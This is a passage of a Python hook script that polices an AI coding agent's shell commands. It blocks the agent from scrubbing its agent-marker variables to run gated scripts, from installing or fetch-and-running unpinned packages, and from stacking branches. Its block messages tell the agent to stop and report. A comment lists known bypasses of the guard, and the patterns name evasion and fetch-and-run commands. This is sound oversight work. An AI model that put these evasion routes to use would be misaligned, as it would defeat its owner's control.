_PYTHON_WORD_RE = re.compile(r"^(?:python(?:\d+(?:\.\d+)*)?|pypy\d*)$")
_WRAPPER_ARG_FLAGS = frozenset({"-u", "-g", "-C", "-S", "-P", "--unset", "--chdir",
                                "--split-string", "--user", "--group"})
_EVERY_MARKER = "every agent marker (env -i clears the whole environment)"
MARKER_SCRUB_HELP = (
    "🔒 Blocked: this command removes or blanks {marker} and runs `{script}`. That "
    "script refuses to run where Claude Code's agent markers are set, so that a "
    "session cannot place its own dispatch pin, install or change the pipeline, or "
    "read the owner's stored credentials. Removing a marker is the way around that "
    "refusal. Stop and report what you were trying to do; do not respell the command. "
    "If the step is needed, it is the owner's, run in their own terminal."
)


def _marker_scrubbed(texts):
    """The agent marker this simple command removes or blanks, or None."""
    for t in texts:
        name, eq, val = t.partition("=")
        if eq and not val and name in _AGENT_MARKERS:      # M= / M='' / env M=
            return name
    for i, t in enumerate(texts):
        word = t.rsplit("/", 1)[-1]
        if word == "unset" or (word == "export" and "-n" in texts[i + 1:]):
            hit = next((a for a in texts[i + 1:] if a in _AGENT_MARKERS), None)
            if hit:
                return hit
        if word != "env":
            continue
        j = i + 1
        while j < len(texts) and texts[j].startswith("-"):
            a = texts[j]
            if a in ("-", "--ignore-environment"):
                return _EVERY_MARKER
            if a.startswith("--"):
                name = a.partition("=")[2] if a.startswith("--unset=") else (
                    texts[j + 1] if a == "--unset" and j + 1 < len(texts) else "")
                if name in _AGENT_MARKERS:
                    return name
                j += 2 if a in _WRAPPER_ARG_FLAGS else 1
                continue
            cluster = a[1:]
            if "i" in cluster.split("u", 1)[0]:             # -i, -vi, -iu M: all of it
                return _EVERY_MARKER
            if "u" in cluster:                               # -u M, -uM, -vu M
                rest = cluster.split("u", 1)[1]
                name = rest or (texts[j + 1] if j + 1 < len(texts) else "")
                if name in _AGENT_MARKERS:
                    return name
                j += 1 if rest else 2
                continue
            j += 2 if a in _WRAPPER_ARG_FLAGS else 1
    return None


def _run_word_index(texts):
    """Index of the word a simple command runs, or None. One reading for every guard: see
    _command_word_index."""
    return _command_word_index(texts)


def _gated_script_run(texts):
    """The gated kit script this simple command RUNS, or None: its command word, or
    the script a Python interpreter is given (inline code and modules are not)."""
    k = _run_word_index(texts)
    if k is None:
        return None
    if _GATED_SCRIPT_RE.search(texts[k]):
        return texts[k]
    if not _PYTHON_WORD_RE.match(texts[k].rsplit("/", 1)[-1]):
        return None
    m = k + 1
    while m < len(texts) and texts[m].startswith("-") and texts[m] != "-":
        a = texts[m]
        if not a.startswith("--") and ("c" in a[1:] or "m" in a[1:]):
            return None                                       # -c code / -m module
        m += 2 if a in ("-W", "-X") else 1
    if m < len(texts) and _GATED_SCRIPT_RE.search(texts[m]):
        return texts[m]
    return None


def _marker_scrub_block(cmd):
    """(marker, script) when a command line runs a gated kit script while it removes
    or blanks an agent marker, else None. Reads the RAW command through the shell
    lexer, so quoted text (a grep pattern, a message) is one word, never a command."""
    commands = [[w[0] for w in words] for words in _shell_commands(cmd)]
    script = next((s for s in map(_gated_script_run, commands) if s), None)
    if not script:
        return None
    marker = next((m for m in map(_marker_scrubbed, commands) if m), None)
    return (marker, script) if marker else None


# ── Install guard: a session installs only what a lockfile already pins ───────
# Added 2026-12-23. An install runs other people's code as this account: a package's
# install scripts at once, and the package itself the first time anything imports it.
# Under bypassPermissions a session could add a package, or run one straight from a
# registry with npx, with no prompt. A model can also name a package that does not
# exist, which is how a squatted name gets installed. So choosing WHICH code arrives is
# the owner's step, like a merge:
#
#   allowed   each tool's lockfile-faithful install: `npm ci`, `pnpm install
#             --frozen-lockfile`, `yarn install --immutable`, `bun install
#             --frozen-lockfile`, `uv sync --locked`, `poetry install`, `pip install
#             --require-hashes -r <file>`; and running a tool the project already has
#             (`npx <tool>` whose command link is in a node_modules/.bin at or above the
#             directory, or whose package npm's local prefix holds: see _project_has_tool).
#   blocked   adding, updating or re-resolving (`npm install [pkg]`, `npm update`,
#             `npm audit fix`, `pip install`, `uv add`, `brew install`, …) and
#             fetch-and-run (`npx <not installed>`, `pnpm dlx`, `uvx`, `pipx run`, …).
#
# Reads the RAW command through the shell lexer, so a grep pattern, a commit message or
# an echo that only NAMES an install is one word of another command, never a command of
# its own. Wrappers (`sudo`, `env`, `xargs`), `sh -c`, `$(…)`, `python -m pip` and
# `corepack <tool>` are followed. The directory an `npx` runs in is the folder the call
# says its shell starts in (the app's terminal has a `cwd` of its own), else the payload's
# `cwd`, moved by each literal `cd` on the line.
#
# `--help` or `-h` allows a command only among the tool's own options, before the first
# word that is not an option: `npm install --help` prints help and runs nothing. After
# that word the flag belongs to what the command runs, so `npx cowsay --help` and
# `uvx ruff --help` still fetch a package and run it, and are judged like any other.
#
# Advisory, like every Bash pattern guard (docs/SECURITY.md). These get past it: a tool
# named by a variable (`$PM install x`; a variable in its path alone does not hide it,
# `$DIR/npm install x` is judged), an install inside a script or a package.json script, an
# install behind a wrapper the lexer's table does not list or inside a string another command
# runs (`flock`, `parallel`, `env -S`, `watch`, `ssh`: see _WRAPPERS), a value
# flag this table does not know placed before the subcommand, a tool or a subcommand
# this table does not list (`pip download`, `go run pkg@version`, `deno run <url>`, a
# system package manager such as `apt-get`), and a lockfile entry written by hand and
# then installed with `npm ci`. It makes the ordinary path visible and the owner's. The
# layers that hold are review of the lockfile diff, CI's own clean install,
# `ignore-scripts`, and a sandbox with a network allowlist.
INSTALL_GUARD_ON = True     # a project whose sessions may add packages sets this False
INSTALL_HELP = (
    "🔒 Blocked: `{what}` {why}. An install runs other people's code as this account, "
    "so choosing which code arrives is the owner's step, like a merge. A session "
    "installs only what a lockfile already pins.\n"
    "  Allowed here: {allowed}\n"
    "  If the package or the new version is needed: stop, and print the exact command "
    "for the owner to run in their own terminal, with one line on why. In an unattended "
    "session, ask in the ticket instead. Do not respell the command, and do not write "
    "lockfile entries by hand."
)
_INSTALL_WHY = {
    "add": "adds or changes a package",
    "resolve": "can resolve new versions and rewrite the lockfile",
    "fetch": "fetches a package from a registry and runs it",
    "system": "installs software for the whole machine or account",
    "dynamic": "takes its subcommand or its package from a variable the hook cannot read",
    "notlocal": ("names a tool this project does not have installed, so it would be "
                 "fetched from the registry and run"),
    "nodir": ("runs in a directory the hook cannot read (a variable or a substitution), "
              "so it cannot tell whether the tool is installed there"),
}
_NOTHING_ALLOWED = "nothing: this one is always the owner's step"
_EXEC_ALLOWED = ("`npx --no <tool>` (it never downloads), a tool `npm ci` has installed "
                 "in this project, or the tool run by its own name")
_NPM_INSTALL = ("install", "i", "add", "in", "ins", "inst", "insta", "instal",
                "isnt", "isnta", "isntal", "isntall")
_EXEC_VALUE_FLAGS = ("-c", "--call", "-w", "--workspace", "--prefix", "--registry",
                     "--cache", "--userconfig")
_HELP_FLAGS = ("--help", "-h")
# Per tool: `subs` maps a subcommand to its rule, or to a dict of the next word's rules
# ("" = no further word). A subcommand that is not listed is allowed. Rules:
#   ("install", flags)       blocked unless one of `flags` is given
#   ("always", why)          blocked
#   ("exec",)                blocked unless the tool it runs is already installed here
#   ("operand", why)         blocked when a word follows (`npm init <initializer>`)
#   ("has", text, why)       blocked when a word contains `text` (`go install x@v`)
#   ("flag", flags, why)     blocked when one of `flags` comes before the first word
_PKG_TOOLS = {
    "npm": {
        "allowed": "`npm ci` (it installs exactly what the lockfile pins)",
        "value_flags": ("--prefix", "-C", "--workspace", "-w", "--cache", "--userconfig",
                        "--globalconfig", "--registry", "--loglevel", "--tag", "--otp",
                        "--before", "--omit", "--include", "--location", "--scope"),
        "subs": dict(
            [(a, ("install", ())) for a in _NPM_INSTALL]
            + [(a, ("always", "add")) for a in ("update", "up", "upgrade", "udpate",
                                                "install-test", "it", "dedupe", "ddp")]
            + [(a, ("exec",)) for a in ("exec", "x")]
            + [(a, ("operand", "fetch")) for a in ("init", "create", "innit")]
            + [("audit", {"fix": ("always", "add")})]),
    },
    "npx": {"allowed": _EXEC_ALLOWED, "exec": True},
    "bunx": {"allowed": _EXEC_ALLOWED, "exec": True},
    "pnpx": {"allowed": _NOTHING_ALLOWED, "always": "fetch"},
    "uvx": {"allowed": _NOTHING_ALLOWED, "always": "fetch"},
    "pnpm": {
        "allowed": "`pnpm install --frozen-lockfile`",
        "value_flags": ("-C", "--dir", "--filter", "-F", "--store-dir", "--registry"),
        "subs": {"add": ("always", "add"), "install": ("install", ("--frozen-lockfile",)),
                 "i": ("install", ("--frozen-lockfile",)), "update": ("always", "add"),
                 "up": ("always", "add"), "upgrade": ("always", "add"),
                 "dlx": ("always", "fetch"), "create": ("always", "fetch")},
    },
    "yarn": {
        "allowed": "`yarn install --immutable`",
        "value_flags": ("--cwd", "--registry", "--cache-folder", "--modules-folder"),
        "subs": {"": ("install", ("--immutable", "--frozen-lockfile", "--version", "-v")),
                 "install": ("install", ("--immutable", "--frozen-lockfile")),
                 "add": ("always", "add"), "up": ("always", "add"),
                 "upgrade": ("always", "add"), "upgrade-interactive": ("always", "add"),
                 "dlx": ("always", "fetch"), "create": ("always", "fetch"),
                 "global": {"add": ("always", "system"), "upgrade": ("always", "system")}},
    },
    "bun": {
        "allowed": "`bun install --frozen-lockfile`",
        "value_flags": ("--cwd", "--config", "-c"),
        "subs": {"add": ("always", "add"), "a": ("always", "add"),
                 "install": ("install", ("--frozen-lockfile",)),
                 "i": ("install", ("--frozen-lockfile",)), "update": ("always", "add"),
                 "x": ("exec",), "create": ("always", "fetch"), "c": ("always", "fetch")},
    },
    "pip": {
        "allowed": ("`pip install --require-hashes -r <file>` (every package pinned by "
                    "its hash)"),
        "value_flags": ("--proxy", "--cache-dir", "--log", "--python", "--cert",
                        "--client-cert", "--trusted-host", "--retries", "--timeout",
                        "--exists-action"),
        "subs": {"install": ("install", ("--require-hashes",)), "wheel": ("always", "add")},
    },
    "uv": {
        "allowed": "`uv sync --locked`",
        "value_flags": ("--project", "--directory", "--config-file", "--cache-dir",
                        "--python", "-p", "--color"),
        "subs": {"add": ("always", "add"),
                 "sync": ("install", ("--locked", "--frozen")),
                 "lock": ("install", ("--check", "--locked")),
                 "run": ("flag", ("--with", "--with-editable", "--with-requirements"), "add"),
                 "pip": {"install": ("install", ("--require-hashes",)),
                         "sync": ("install", ("--require-hashes",))},
                 "tool": {"install": ("always", "system"), "run": ("always", "fetch"),
                          "upgrade": ("always", "system")}},
    },
    "pipx": {
        "allowed": _NOTHING_ALLOWED,
        "subs": dict([(a, ("always", "system")) for a in ("install", "inject", "upgrade",
                                                         "upgrade-all", "reinstall",
                                                         "reinstall-all")]
                     + [("run", ("always", "fetch"))]),
    },
    "poetry": {
        "allowed": "`poetry install` (it installs what poetry.lock pins)",
        "subs": {"add": ("always", "add"), "update": ("always", "add"),
                 "lock": ("always", "add"),
                 "self": {"add": ("always", "system"), "update": ("always", "system")}},
    },
    "conda": {
        "allowed": _NOTHING_ALLOWED,
        "subs": {"install": ("always", "system"), "create": ("always", "system"),
                 "update": ("always", "system"), "upgrade": ("always", "system"),
                 "env": {"create": ("always", "system"), "update": ("always", "system")}},
    },
    "brew": {
        "allowed": _NOTHING_ALLOWED,
        "subs": {"install": ("always", "system"), "reinstall": ("always", "system"),
                 "upgrade": ("always", "system"), "tap": ("always", "system"),
                 "bundle": {"": ("always", "system"), "install": ("always", "system")}},
    },
    "gem": {
        "allowed": _NOTHING_ALLOWED,
        "subs": {"install": ("always", "system"), "update": ("always", "system")},
    },
    "bundle": {
        "allowed": "`bundle install` (it installs what Gemfile.lock pins)",
        "subs": {"add": ("always", "add"), "update": ("always", "add")},
    },
    "cargo": {
        "allowed": "`cargo build --locked`",
        "subs": {"install": ("always", "system"), "add": ("always", "add"),
                 "update": ("always", "add")},
    },
    "go": {
        "allowed": "`go build` and `go mod download` (go.sum pins what they fetch)",
        "subs": {"get": ("always", "add"), "install": ("has", "@", "system")},
    },
    "deno": {
        "allowed": "`deno install --frozen`",
        "subs": {"add": ("always", "add"), "install": ("install", ("--frozen",)),
                 "i": ("install", ("--frozen",))},
    },
}
_PKG_ALIASES = {"yarnpkg": "yarn", "mamba": "conda", "micromamba": "conda",
                "bundler": "bundle"}
_PIP_WORD_RE = re.compile(r"^pip(?:\d+(?:\.\d+)*)?$")
_PY_PKG_MODULES = frozenset({"pip", "uv", "pipx", "poetry"})
_COREPACK_TOOLS = frozenset({"npm", "npx", "pnpm", "pnpx", "yarn", "yarnpkg"})


def _pkg_tool(head):
    """The table key for a command word: `pip3.12` is pip, `yarnpkg` is yarn."""
    if head in _PKG_TOOLS:
        return head
    return "pip" if _PIP_WORD_RE.match(head) else _PKG_ALIASES.get(head)


def _has_flag(words, flags):
    """True when a literal word is one of `flags`, bare or as `flag=value`."""
    return any(not dyn and (t in flags or t.partition("=")[0] in flags) for t, dyn in words)


def _operand_index(words, start, value_flags=()):
    """Index of the first word from `start` that is not an option or an option's
    value, or None."""
    j = start
    while j < len(words):
        t = words[j][0]
        if not t.startswith("-"):
            return j
        j += 2 if t in value_flags else 1
    return None


def _own_help(words):
    """True when `--help` or `-h` is among the options before the first word that is not
    an option: the tool prints its help and runs nothing. After that word the flag
    belongs to whatever the command runs."""
    for t, _ in words:
        if not t.startswith("-"):
            return False
        if t in _HELP_FLAGS:
            return True
    return False


def _project_has_tool(name, here):
    """True when `name` is a local file, or a command link a node_modules at or above
    `here` already holds, or a package or a command of npm's local prefix. False when it
    is none of those, so running it would fetch it. None when `here` is unknown.

    npm looks for a command link (node_modules/.bin/<name>) in every folder up to the
    root. For the package itself, and for the project's own name and `bin`, it looks
    only in its local prefix: the first folder at or above `here` that holds a
    package.json or a node_modules. A worktree nested inside the main checkout is its
    own prefix, so a package only the main checkout has installed is fetched there."""
    if name.startswith((".", "/", "~")):
        return True                           # a path: a local file, nothing is fetched
    if not name or "@" in name.lstrip("@"):
        return False                          # nothing named, or name@version: asks the registry
    scope, slash, sub = name.partition("/")
    if slash and not (scope.startswith("@") and "/" not in sub):
        return False                          # owner/repo, a URL, a git spec: npm fetches it
    if not here:
        return None
    d, prefix = here, None
    while True:
        mods = os.path.join(d, "node_modules")
        if os.path.exists(os.path.join(mods, ".bin", name)):
            return True                       # a command link: looked for in every folder up
        manifest = os.path.join(d, "package.json")
        if prefix is None and (os.path.isfile(manifest) or os.path.isdir(mods)):
            prefix = d                        # npm's local prefix: only this folder's tree counts
            if os.path.isfile(os.path.join(mods, name, "package.json")):
                return True
            try:
                with open(manifest, encoding="utf-8") as fh:
                    own = json.load(fh)
                bins = own.get("bin") if isinstance(own, dict) else None
                if isinstance(own, dict) and (name == own.get("name") or (
                        isinstance(bins, dict) and name in bins)):
                    return True
            except (OSError, ValueError):
                pass
        up = os.path.dirname(d)
        if up == d:
            return False
        d = up


def _exec_why(after, here):
    """(why, tool) for a fetch-and-run command (`npx`, `npm exec`, `bunx`) that is
    blocked, or None when everything it names is already installed in the project."""
    named, j, picked = [], 0, False
    while j < len(after):
        t, dyn = after[j]
        if not t.startswith("-"):
            break
        if t in ("--no", "--no-install"):
            return None                       # never downloads
        flag, eq, val = t.partition("=")
        if flag in ("-p", "--package"):       # the package to fetch: `-p x`, `--package=x`
            picked = True
            named.extend([(val, dyn)] if eq else after[j + 1:j + 2])
            j += 1 if eq else 2
        else:
            j += 2 if (flag in _EXEC_VALUE_FLAGS and not eq) else 1
    if not picked:
        named.extend(after[j:j + 1])          # the word it runs; none for `npx --version`
    for text, dyn in named:
        if dyn:
            return ("dynamic", "")
        got = _project_has_tool(text, here)
        if got is None:
            return ("nodir", text)
        if not got:
            return ("notlocal", text)
    return None


def _install_verdict(head, rest, here):
    """(what, why, allowed) when the simple command `head rest…` installs or fetches a
    package in a form no lockfile pins, else None. `rest` is its (text, dynamic) words."""
    if _PYTHON_WORD_RE.match(head):           # python -m pip install …
        m = 0
        while m < len(rest) and rest[m][0].startswith("-"):
            a, step = rest[m][0], 1
            for n, ch in enumerate(a[1:], 2):  # short options in one word: -Im, -mpip, -Wx
                if ch == "m":                 # the module to run: the rest of the word, or the next
                    mod = a[n:] or next((w[0] for w in rest[m + 1:]), None)
                    tail = rest[m + (1 if a[n:] else 2):]
                    return _install_verdict(mod, tail, here) if mod in _PY_PKG_MODULES else None
                if ch in ("W", "X"):          # takes a value: the rest of the word, or the next
                    step = 1 if a[n:] else 2
                    break
            m += step
        return None
    if head == "corepack":                    # corepack pnpm add …
        first = next((w[0] for w in rest), None)
        return _install_verdict(first, rest[1:], here) if first in _COREPACK_TOOLS else None
    tool = _pkg_tool(head)
    if tool is None:
        return None
    spec = _PKG_TOOLS[tool]
    if spec.get("exec"):
        hit = _exec_why(rest, here)
        return ((tool + " " + hit[1]).strip(), hit[0], spec["allowed"]) if hit else None
    if spec.get("always"):
        return None if _own_help(rest) else (tool, spec["always"], spec["allowed"])
    rules, at, shown, value_flags = spec["subs"], 0, tool, spec.get("value_flags", ())
    while True:
        j = _operand_index(rest, at, value_flags)
        if _has_flag(rest[at:j] if j is not None else rest[at:], _HELP_FLAGS):
            return None                       # the tool's own help: it runs nothing
        if j is not None and rest[j][1]:
            return (shown + " …", "dynamic", spec["allowed"])
        key = rest[j][0] if j is not None else ""
        rule = rules.get(key)
        if rule is None:
            return None
        if key:
            shown += " " + key
        at = j + 1 if j is not None else len(rest)
        if not isinstance(rule, dict):
            break
        rules, value_flags = rule, ()
    after = rest[at:]
    if _own_help(after):
        return None                           # `npm install --help`: the subcommand's own help
    kind = rule[0]
    if kind == "exec":
        hit = _exec_why(after, here)
        why = hit[0] if hit else None
        shown = (shown + " " + hit[1]).strip() if hit else shown
    elif kind == "always":
        why = rule[1]
    elif kind == "install":
        named = _operand_index(after, 0) is not None
        why = None if _has_flag(rest, rule[1]) else ("add" if named else "resolve")
    elif kind == "operand":
        why = rule[1] if _operand_index(after, 0) is not None else None
    elif kind == "has":
        why = rule[2] if any(rule[1] in t and not t.startswith("-") for t, _ in after) else None
    else:                                     # "flag": only the options before the first word
        first = _operand_index(after, 0)
        why = rule[2] if _has_flag(after[:first] if first is not None else after, rule[1]) else None
    return (shown, why, spec["allowed"]) if why else None


def _install_block(cmd, cwd):
    """The block text for the first command on the line that installs or fetches a
    package in a form no lockfile pins, or "" when none does."""
    here = cwd if isinstance(cwd, str) and os.path.isabs(cwd) else None
    for words in _shell_commands(cmd):
        texts = [w[0] for w in words]
        k = _run_word_index(texts)
        if k is None:
            continue
        head = os.path.basename(texts[k])     # `/opt/bin/npm` and `$DIR/npm` are npm
        if head in ("cd", "pushd"):
            arg = next((w for w in words[k + 1:] if not w[0].startswith("-")), None)
            here = None if arg is None or arg[1] else _expand_path(arg[0], here)
        # `command -v npm` looks a tool up and runs nothing.
        looked_up = "command" in texts[:k] and any(t in ("-v", "-V") for t in texts[:k])
        verdict = None if looked_up else _install_verdict(head, words[k + 1:], here)
        if verdict:
            what, why, allowed = verdict
            return INSTALL_HELP.format(what=what[:60], why=_INSTALL_WHY[why], allowed=allowed)
    return ""


# ── reading git, cheaply and never raising ────────────────────────────────────
def _git_in(dirpath, *args, timeout=3):
    """stdout of a READ-ONLY git command run in `dirpath`, or None on any failure."""
    try:
        r = subprocess.run(["git", "-C", dirpath, *args], capture_output=True,
                           text=True, timeout=timeout, env=_child_env())
    except Exception:
        return None
    return r.stdout.strip() if r.returncode == 0 else None


_STACK_CACHE = {}


def _cached(key, fn):
    if key not in _STACK_CACHE:
        try:
            _STACK_CACHE[key] = fn()
        except Exception:
            _STACK_CACHE[key] = None
    return _STACK_CACHE[key]


def _configured_default_branch() -> str:
    """`github.defaultBranch` from the COMMITTED `delivery.json` (contract §1), or
    "" when the pipeline is off, the value is unusable, or the only copy found is
    the WORKING TREE one. `_read_delivery_config` falls back to the working tree
    for the adoption PR; this guard does not accept that fallback, because a
    session that could name its own base branch could name a feature branch."""
    try:
        if not _pipeline_configured():
            return ""
        cfg, source = _read_delivery_config()
        if not isinstance(cfg, dict) or not source or "working tree" in source:
            return ""
        gh_cfg = cfg.get("github")
        name = gh_cfg.get("defaultBranch") if isinstance(gh_cfg, dict) else None
        if not isinstance(name, str):
            return ""
        name = name.strip()
        if not name or "{{" in name or not re.match(r"^[\w][\w./-]*$", name):
            return ""
        return name
    except Exception:
        return ""


def _origin_head(dirpath) -> str:
    """The branch `refs/remotes/origin/HEAD` names — the remote's default branch as
    `git clone` recorded it — or "". Trusted like origin/main: the config-anchor
    guard refuses the session's ways of repointing it (`git remote set-head`,
    `git symbolic-ref … origin/HEAD <ref>`, writes under `.git/`)."""
    def read():
        out = _git_in(dirpath, "symbolic-ref", "--quiet", "--short", "refs/remotes/origin/HEAD")
        return out[len("origin/"):] if out and out.startswith("origin/") else ""
    return _cached(("origin-head", dirpath), read) or ""


def _base_branches(dirpath=None) -> set:
    """The branch names a feature branch may be cut FROM and merged INTO: `main`
    and `master`, plus the configured default and the remote's recorded default.
    WIDENING ONLY — an unreadable source adds nothing and removes nothing, so a
    stale or absent one can never take `main` away from the conflict loop."""
    names = set(PROTECTED_BRANCHES)
    for extra in (_configured_default_branch(), _origin_head(dirpath or PROJECT_ROOT)):
        if extra:
            names.add(extra)
    return names


def _remotes(dirpath):
    out = _cached(("remotes", dirpath), lambda: _git_in(dirpath, "remote"))
    return set(out.split()) if out else {"origin", "upstream"}


def _base_tips(dirpath, bases):
    """Commit ids of every base branch that exists here, local or remote-tracking."""
    def read():
        pats = []
        for b in sorted(bases):
            pats += ["refs/heads/" + b, "refs/remotes/*/" + b]
        out = _git_in(dirpath, "for-each-ref", "--format=%(objectname)", *pats)
        return sorted(set(out.split())) if out else []
    return _cached(("tips", dirpath, tuple(sorted(bases))), read) or []


def _strip_decor(ref):
    """`origin/main~2` → `origin/main`. Everything from the first `~`, `^` or `@{`
    on is decoration — check-ref-format forbids all three in a name. Linear."""
    return re.split(r"[~^]|@\{", ref, maxsplit=1)[0]


def _is_base_name(name, dirpath):
    """Exact membership in the base set, asking git only when `name` is not
    `main`/`master`/the configured default — so the common case costs nothing."""
    if name in PROTECTED_BRANCHES:
        return True
    cfgd = _configured_default_branch()
    if cfgd and name == cfgd:
        return True
    oh = _origin_head(dirpath)
    return bool(oh) and name == oh


def _is_remote(name, dirpath):
    return name == "origin" or name in _remotes(dirpath)


def _names_base(ref, dirpath):
    """True when `ref` literally NAMES a base branch: `main`, `refs/heads/main`,
    `refs/remotes/<any>/main`, or `<remote>/main` for a remote this checkout has.
    The remote segment is only stripped when it IS a remote, so a feature branch
    called `feat/main` is not mistaken for a base."""
    r = _strip_decor(ref)
    if not r:
        return False
    if _is_base_name(r, dirpath):
        return True
    if r.startswith("refs/heads/"):
        return _is_base_name(r[len("refs/heads/"):], dirpath)
    if r.startswith("refs/remotes/"):
        rest = r[len("refs/remotes/"):]
        return "/" in rest and _is_base_name(rest.split("/", 1)[1], dirpath)
    if "/" in r:
        remote, name = r.split("/", 1)
        return _is_base_name(name, dirpath) and _is_remote(remote, dirpath)
    return False


def _branch_part(ref, dirpath):
    """The branch a ref names with any `refs/heads/`, `refs/remotes/<r>/` or
    `<remote>/` prefix removed (the last only for a real remote)."""
    r = _strip_decor(ref)
    if r.startswith("refs/heads/"):
        return r[len("refs/heads/"):]
    if r.startswith("refs/remotes/"):
        rest = r[len("refs/remotes/"):]
        return rest.split("/", 1)[1] if "/" in rest else rest
    if "/" in r and _is_remote(r.split("/", 1)[0], dirpath):
        return r.split("/", 1)[1]
    return r


def _unseen(ref):
    """Why the hook cannot know what `ref` will point at when the command runs, or
    None when it can."""
    if ref == "-" or re.match(r"^@\{-\d+\}", ref):
        return "the previously checked-out branch is decided when the command runs"
    if _strip_decor(ref) in ("FETCH_HEAD", "MERGE_HEAD", "ORIG_HEAD"):
        return "it is whatever the most recent fetch left behind"
    return None


def _ahead_of_base(dirpath, commitish, bases):
    """True: `commitish` carries commits no base branch has. False: every commit it
    carries is already on a base. None: cannot tell (unresolvable, no base branch
    exists here, or git failed) — callers decide the direction."""
    tips = _base_tips(dirpath, bases)
    if not tips:
        return None
    sha = _git_in(dirpath, "rev-parse", "--verify", "--quiet", "--end-of-options",
                  commitish + "^{commit}")
    if not sha:
        return None
    out = _git_in(dirpath, "rev-list", "-n", "1", sha, "--not", *tips)
    if out is None:
        return None
    return bool(out)


def _no_base_here(dirpath, bases):
    return not _base_tips(dirpath, bases)


# ── per-command parsing ───────────────────────────────────────────────────────
_GIT_GLOBAL_VALUE_FLAGS = {"-C", "-c", "--git-dir", "--work-tree", "--namespace",
                           "--super-prefix", "--config-env", "--exec-path"}
_GIT_SUBCOMMANDS = frozenset({"checkout", "switch", "branch", "merge", "pull", "worktree",
                              "rebase", "push", "config"})


def _split_cluster(tok, value_letters):
    """A short-flag cluster (`-qb`, `-dBfeat/x`) as [(letter, attached_value)]:
    letters up to the first one in `value_letters`, which takes the rest of the
    cluster (or "" if nothing is attached, meaning the next word)."""
    out = []
    body = tok[1:]
    for k, ch in enumerate(body):
        if ch in value_letters:
            out.append((ch, body[k + 1:]))
            return out
        out.append((ch, None))
    return out


def _walk_args(toks, value_long, value_short, bool_short=""):
    """Walk a subcommand's arguments. Returns (flags, positionals), where flags is a
    list of (name, value) — name like `--base` or `-b`, value the attached or next
    word for a value-taking flag, else None. `--` ends option parsing."""
    flags, pos, i = [], [], 0
    while i < len(toks):
        t = toks[i]
        if t == "--":
            pos.extend(toks[i + 1:])
            break
        if t.startswith("--") and len(t) > 2:
            name, eq, val = t.partition("=")
            if name in value_long and not eq:
                flags.append((name, toks[i + 1] if i + 1 < len(toks) else ""))
                i += 2
                continue
            flags.append((name, val if eq else None))
            i += 1
            continue
        if t.startswith("-") and len(t) > 1:
            consumed_next = False
            for letter, attached in _split_cluster(t, value_short):
                if letter in value_short:
                    if attached:
                        flags.append(("-" + letter, attached))
                    else:
                        flags.append(("-" + letter, toks[i + 1] if i + 1 < len(toks) else ""))
                        consumed_next = True
                else:
                    flags.append(("-" + letter, None))
            i += 2 if consumed_next else 1
            continue
        pos.append(t)
        i += 1
    return flags, pos


def _git_invocation(words, line_dir):
    """(subcommand, argument words, directory git acts in) for a git command, or
    None. `git -C a -C b` composes like git does; `git-merge` (the dashed plumbing
    name) counts."""
    texts = [w[0] for w in words]
    k = _command_word_index(texts)
    if k is None:
        return None
    head = texts[k].rsplit("/", 1)[-1]
    if head.startswith("git-") and head[4:] in _GIT_SUBCOMMANDS:
        return head[4:], words[k + 1:], line_dir
    if head != "git":
        return None
    d, i = line_dir, k + 1
    while i < len(words) and texts[i].startswith("-"):
        t = texts[i]
        if t == "-C" and i + 1 < len(words):
            val, dyn = words[i + 1]
            if dyn or val.startswith("~") and val != "~" and not val.startswith("~/"):
                d = None                               # cannot resolve it: fall back
            elif d is not None:
                d = os.path.join(d, os.path.expanduser(val))
            i += 2
            continue
        i += 2 if t in _GIT_GLOBAL_VALUE_FLAGS else 1
    if i >= len(words):
        return None
    return texts[i], words[i + 1:], d


def _stack_verdict(cmd, start=None):
    """(help_template, kwargs) for the first stacking move on the line, else None.
    `start` is the folder the call says its shell starts in (the app's terminal), if any.
    The caller adds `base=`. Reads the RAW command (not the prose-stripped one):
    the lexer keeps a quoted message as one inert word, and prose-stripping would
    erase a quoted start point (`-t "origin/feat/y"`)."""
    if not cmd or not re.search(r"git|gh", cmd):
        return None
    try:
        line_dir = start or os.getcwd()
    except Exception:
        line_dir = PROJECT_ROOT
    heads = {}                       # dir -> ("ref", name) | ("detached", ref) | ("unknown", why)

    def resolve_dir(d):
        return os.path.realpath(d) if d else PROJECT_ROOT

    def current(d):
        """(kind, value) for the HEAD git will act on in `d`."""
        if d in heads:
            return heads[d]
        b = _git_in(d, "rev-parse", "--abbrev-ref", "HEAD")
        if not b:
            return ("none", "")
        return ("detached", "HEAD") if b == "HEAD" else ("ref", b)

    def shown(bases):
        return ", ".join("`%s`" % b for b in sorted(bases))

    def start_blocks(d, bases, start, new=""):
        """(template, kwargs) when cutting a branch from `start` would stack."""
        text, dyn = start
        if dyn:
            return STACK_UNSEEN_HELP, {"ref": text, "why": "it is expanded by the shell",
                                       "verb": "branch", "bases": shown(bases)}
        why = _unseen(text)
        if why:
            return STACK_UNSEEN_HELP, {"ref": text, "why": why, "verb": "branch",
                                       "bases": shown(bases)}
        if _names_base(text, d):
            return None
        if new and _branch_part(text, d) == new and _strip_decor(text) != new:
            return None                                # its own remote copy
        ahead = _ahead_of_base(d, text, bases)
        if ahead is False or (ahead is None and _no_base_here(d, bases)):
            return None
        return STACK_CREATE_HELP, {"new": new or "<branch>", "origin": "`%s`" % text,
                                   "bases": shown(bases)}

    def implicit_blocks(d, bases, new):
        kind, val = current(d)
        if kind == "none":
            return None                                # not a repo / no commits: git decides
        if kind == "unknown":
            return STACK_UNSEEN_HELP, {"ref": "HEAD", "why": val, "verb": "branch",
                                       "bases": shown(bases)}
        if kind == "ref" and _is_base_name(val, d):
            return None
        ahead = _ahead_of_base(d, val if kind in ("ref", "detached") else "HEAD", bases)
        if ahead is False or ahead is None:
            return None                                # on the base, or nothing to measure
        where = ("the current branch `%s`" % val) if kind == "ref" and val != "HEAD" \
            else ("`%s`" % val if val != "HEAD" else "a detached HEAD")
        return STACK_CREATE_HELP, {"new": new or "<branch>", "origin": where,
                                   "bases": shown(bases)}

    def merge_blocks(d, bases, ref, verb):
        text, dyn = ref
        if dyn:
            return STACK_UNSEEN_HELP, {"ref": text, "why": "it is expanded by the shell",
                                       "verb": verb, "bases": shown(bases)}
        if re.match(r"^(?:HEAD)?@\{(?:u|upstream|push)\}$", text, re.I) or text == "HEAD":
            return None                                # this branch's own upstream
        why = _unseen(text)
        if why:
            return STACK_UNSEEN_HELP, {"ref": text, "why": why, "verb": verb,
                                       "bases": shown(bases)}
        if _names_base(text, d):
            return None
        kind, cur = current(d)
        if kind == "ref" and _branch_part(text, d) == cur:
